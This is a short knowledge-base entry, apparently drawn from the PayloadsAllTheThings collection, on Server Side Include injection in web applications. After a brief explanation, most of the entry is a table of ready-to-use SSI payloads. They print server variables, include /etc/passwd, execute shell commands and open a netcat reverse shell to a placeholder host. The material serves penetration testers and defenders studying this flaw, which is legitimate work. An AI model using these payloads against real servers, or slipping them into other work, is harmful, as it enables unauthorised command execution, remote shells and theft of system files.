---
id: patt-server-side-include-injection-methodology
name: Server Side Include Injection — Methodology
description: SSI Injection occurs when an attacker can input Server Side Include directives into a web application. SSIs are directives that can include files, execute comma
tags: [web, payloadsallthethings, ssi]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Server Side Include Injection/README.md
---

## Methodology

SSI Injection occurs when an attacker can input Server Side Include directives into a web application. SSIs are directives that can include files, execute commands, or print environment variables/attributes. If user input is not properly sanitized within an SSI context, this input can be used to manipulate server-side behavior and access sensitive information or execute commands.

SSI format: `<!--#directive param="value" -->`

| Description             | Payload                                                                               |
| ----------------------- | ------------------------------------------------------------------------------------- |
| Print the date          | `<!--#echo var="DATE_LOCAL" -->`                                                      |
| Print the document name | `<!--#echo var="DOCUMENT_NAME" -->`                                                   |
| Print all the variables | `<!--#printenv -->`                                                                   |
| Setting variables       | `<!--#set var="name" value="Rich" -->`                                                |
| Include a file          | `<!--#include file="/etc/passwd" -->`                                                 |
| Include a file          | `<!--#include virtual="/index.html" -->`                                              |
| Execute commands        | `<!--#exec cmd="ls" -->`                                                              |
| Reverse shell           | `<!--#exec cmd="mkfifo /tmp/f;nc IP PORT 0</tmp/f\|/bin/bash 1>/tmp/f;rm /tmp/f" -->` |
